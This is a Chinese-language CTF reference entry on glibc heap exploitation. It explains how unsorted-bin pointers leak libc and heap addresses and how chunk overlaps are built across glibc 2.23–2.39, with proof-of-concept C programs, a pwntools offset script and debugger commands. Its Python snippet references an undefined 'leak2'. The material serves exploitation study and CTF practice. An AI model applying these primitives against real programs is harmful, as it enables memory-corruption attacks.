---
id: glibc-unsorted-bin-leak-and-overlap
title: "glibc unsorted bin 泄露 main_arena 偏移与 chunk 重叠"
category: 02-Pwn
subcategory: heap
summary: "从 unsorted bin 的 fd/bk 泄露 libc 与堆，并划分重叠路线版本。"
glibc_versions: [">=2.23", "<=2.39"]
arch: [amd64]
platform: [linux]
primitives: [uaf, oob-write, unsorted-bin-leak]
provides: [libc-base-leak, heap-leak, chunk-overlap]
mitigations_bypass: [aslr]
reliability: medium
verified_on: []
tags: [glibc-2.35, glibc-2.39, unsorted-bin, main_arena, main-arena, heap-leak, libc-leak, chunk-overlap, tcache, glibc-2.29]
sources:
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.27/unsorted_bin_attack.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.27/overlapping_chunks.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.35/large_bin_attack.c"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/heap/ptmalloc2/unsorted-bin-attack.md"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/heap/ptmalloc2/leak-heap.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/libc-heap/tcache-bin-attack.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

| 版本 | unsorted bin 利用面 | 对重叠路线的影响 |
|---|---|---|
| 2.23 / 2.25 | 无 tcache；free 大块直接进 unsorted；fd/bk 可泄漏 libc 与堆 | 经典 unsorted_bin_attack、unsorted_bin_into_stack、`overlapping_chunks` 可用 |
| 2.26–2.28 | tcache 引入/默认开启；free 先被 tcache 吸收 | 要让块进 unsorted，先填满对应 tcache 档或用大于 0x410 的请求；old overlap 仍可 |
| 2.29–2.31 | 2.29 增加 unsorted 完整性检查（size/next size/next prev_size/prev_inuse、双链完整性） | `unsorted_bin_attack` 与“直接改 unsorted chunk size 后重分配”旧写法失效；2.29 本地 how2heap 目录仍保留 `fastbin`/`tcache`/`largebin` 变体 |
| 2.32–2.33 | 泄漏路线不变；单链表加 safe-linking，但 unsorted 双链仍不编码 | leak 本身不受影响；用 leak 后的堆指针去编码 tcache/fastbin 的 `next`/`fd` |
| 2.34–2.39 | 旧 hooks 退出；2.35/2.39 本地 how2heap 不再带 `unsorted_bin_attack` PoC | 改用 unsorted leak + Botcake/合法 fake chunk off-by-null 等现代重叠；2.30+ 的 largebin 插入另有检查 |

**结构与偏移（x86_64，标准 NFASTBINS=10）**

| 项 | 值/关系 | 说明 |
|---|---|---|
| `malloc_state` 中 unsorted 头部 | `&main_arena.bins[0] - 0x10` | 伪 chunk 的 `fd` 字段在 `bins[0]`；等于 `main_arena+0x58`（88 十进制） |
| 单个空闲 unsorted chunk 的 fd/bk | 都指向 `main_arena+0x58` | 该 chunk 的 `fd` 可为 libc base 泄漏；`bk` 同理 |
| 多个 unsorted chunk | 部分 `fd/bk` 指向另一个 chunk 头 | 这是堆地址泄漏来源；unsorted 的 `fd/bk` 指向 chunk 头，不是用户区 |
| `main_arena` 的 libc 内偏移 | 构建相关，不固定 | 用目标 libc 的 `nm -an`/带 debug 的 `readelf -Ws` 或 GDB 取；`nm -D` 通常不导出 |
| 2.29+ unsorted 检查报错 | `malloc(): invalid size (unsorted)`、`invalid next size (unsorted)`、`mismatching next->prev_size (unsorted)` 等 | 一旦改坏 unsorted 元数据，`_int_malloc` 直接 `malloc_printerr` |

**old overlap 识别**：2.27 `overlapping_chunks.c` 中 p1/p2 请求 0x4f8（chunk 0x500），p3 请求 0x78（chunk 0x80）；free(p2) 后改 p2 的 size 为 0x581，再 `malloc(0x578)` 得到 p4，p4 覆盖 p3。它依赖 2.29 之前的 unsorted 宽松检查，不能直接移植到现代 glibc。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **泄漏前必须先绕开 tcache**：若 freed chunk 被 tcache 接住，首字是编码后的 `next`，不是 `main_arena`。用同档 7 块填满 tcache，或让块大于 `0x410`（如 0x500），或用 `GLIBC_TUNABLES=glibc.malloc.tcache_count=0` 在本地对照。远程不能假设可改环境变量。
2. **泄漏时机**：fd/bk 只在 chunk 留在 unsorted 时是 bin 指针；一旦被 malloc 重新分配、切分或再次合并，首两个字会被覆盖或改写。先 UAF 读出并保存，再进行下一步分配。
3. **libc 公式**：`leak = main_arena_off + 0x58`，所以 `libc_base = leak - (main_arena_off + 0x58)`；如果题目 libc 的 `NFASTBINS`/ABI 不同，先用调试符号核对 `&main_arena.bins[0]-0x10`，不要死记 0x58。
4. **堆泄漏**：单个 unsorted chunk 的 fd/bk 都是 arena 指针；放入至少两个 unsorted chunk 后，链表中会有一个 `fd/bk` 指向另一 chunk 头，从而得到 heap 地址。这个值是 `mchunkptr`（chunk 基址），不是 `chunk+0x10` 用户指针。
5. **old unsorted attack 已受版本限制**：2.29+ 下把 victim->bk 改成 `target-0x10` 的 `unsorted_bin_attack` 会被 unsorted 检查拦截；不要再把它当作现代任意写原语，只用它做引理/老版本题。
6. **现代重叠不是“改 size 即得”**：2.29+ 可用 House of Botcake（victim 进 unsorted 后与 prev 合并、重入 tcache，产生重叠）、House of Einherjar/2.29+ poison null（合法 fake chunk + 匹配 prev_size）或 tcache 自身的重叠写。每种都要满足对应章节的 header/对齐/计数约束。
7. **2.30+ largebin 注意**：本地 how2heap 2.35 `large_bin_attack.c` 说明 2.30 起大块插入新增两处双链检查，旧 largebin 写任意地址会失败；若拿 unsorted 泄漏后转 largebin，按新版检查的插入路径构造。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```c
/* unsorted_leak.c: 2.27–2.39 均适用；先填满 tcache 再 free 目标，保证进入 unsorted */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
int main(void) {
    setbuf(stdout, NULL);
    void *fill[7], *victim, *guard;
    for (int i = 0; i < 7; i++) fill[i] = malloc(0x100);   /* chunk 0x110 */
    victim = malloc(0x100);
    guard = malloc(0x10);                                  /* 阻止与 top 合并 */
    (void)guard;
    for (int i = 0; i < 7; i++) free(fill[i]);             /* 填满 tcache[0x110] */
    free(victim);                                          /* victim 进入 unsorted */
    uintptr_t fd = *(uintptr_t *)victim;
    uintptr_t bk = *((uintptr_t *)victim + 1);
    printf("victim=%p fd=%#lx bk=%#lx\n", victim, (unsigned long)fd, (unsigned long)bk);
    printf("x86_64 标准布局下 fd = main_arena+0x58；用目标 libc 的 main_arena 偏移换算 base\n");
    return 0;
}
```

```c
/* classic_overlap_227.c: 仅用于 <=2.27 的对照（2.29+ 会被 unsorted 检查截断） */
#include <assert.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
int main(void) {
    setbuf(stdout, NULL);
    char *p1 = malloc(0x500 - 8), *p2 = malloc(0x500 - 8), *p3 = malloc(0x80 - 8);
    memset(p1, '1', 0x500 - 8); memset(p2, '2', 0x500 - 8); memset(p3, '3', 0x80 - 8);
    free(p2);                                   /* 0x500 chunk > tcache 上限，进 unsorted */
    *(size_t *)(p2 - 8) = 0x581;                /* 改 p2 size，扩大覆盖范围 */
    char *p4 = malloc(0x580 - 8);               /* 从 p2 取 0x580 的块，应覆盖 p3 */
    assert(p4 <= p3 && p3 < p4 + (0x580 - 8));
    memset(p4, '4', 0x580 - 8);
    assert(strstr(p3, "4444444444") != NULL);    /* 重叠验证 */
    puts("classic overlap ok (<=2.27)");
    return 0;
}
```

```python
# 偏移提取与 leak 换算；先固定目标 libc，再用 leak 反算
from pwn import ELF
libc = ELF("./libc.so.6", checksec=False)
try:
    main_arena_off = libc.sym["main_arena"]      # 需要符号/调试信息，可能不存在
except KeyError:
    raise SystemExit("stripped libc: 用匹配 debuginfo 的 nm/readelf 取 main_arena 偏移")

unsorted_head_off = 0x58                        # x86_64 标准 NFASTBINS=10；用 GDB 核对
leak = 0x7f0000000000                           # 占位：从 freed unsorted chunk fd 读出
libc_base = leak - (main_arena_off + unsorted_head_off)
print("main_arena_off=", hex(main_arena_off), "libc_base=", hex(libc_base))

# 多 unsorted chunk 时同理：fd/bk 指向另一 chunk 头（非用户区）
chunk_base = leak2 & ~0xf
print("另一个 chunk 头:", hex(chunk_base), "其用户地址:", hex(chunk_base + 0x10))
```

```bash
# 有匹配 debuginfo 时提取 main_arena 偏移；stripped 时 nm 可能没有输出
LIBC=./libc.so.6
nm -an "$LIBC" | awk '$3=="main_arena"{print "main_arena=0x"$1}'
readelf -Ws /usr/lib/debug/.build-id/XX/YYYY.debug | awk '$8=="main_arena"{print $2}'
gdb -q -nx -ex 'file ./libc.so.6' -ex 'p/x &main_arena' -ex 'p/x &main_arena.bins[0]-0x10' -ex quit
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

1. **读到的首字是堆指针/编码值，不是 libc**：free 被 tcache 接住，或该块之前不是 unsorted。填满对应 tcache（7）或改用 >0x410 的 chunk；`heap bins` 确认在 unsorted 后再 UAF 读。
2. **libc base 算错**：套用了别的 libc 的 `main_arena` 偏移，或漏减 `0x58`。核对 Build ID/libc 路径，用同一 libc 的 `nm/readelf` 取偏移，并把结果与 `/proc/<pid>/maps` 的 libc 映射比对。
3. **2.29+ 仍改 unsorted size 做 overlapping_chunks**：报 `malloc(): invalid size (unsorted)`/`mismatching next->prev_size (unsorted)`。换 Botcake、合法 fake chunk 的 off-by-null 或 tcache 重叠路径；不要只把旧 size 改小一点试。
4. **把 unsorted fd 当用户指针**：unsorted `fd/bk` 指向 chunk 头；堆页基址应 `& ~0xfff`，用户地址再加 `0x10`。计算 safe-linking 密钥时，来源仍应是真正 `fd/next` 字段地址的页号，不要把别处页号硬套进来。
5. **分配后再泄漏**：重新 malloc/切分后 fd/bk 已被覆盖。先 `free(victim)` 就通过 UAF 读出并存档，再做 `malloc(0x210)` 等重叠分配；在 GDB 中逐步核对 `victim[0]`、`victim[1]`。
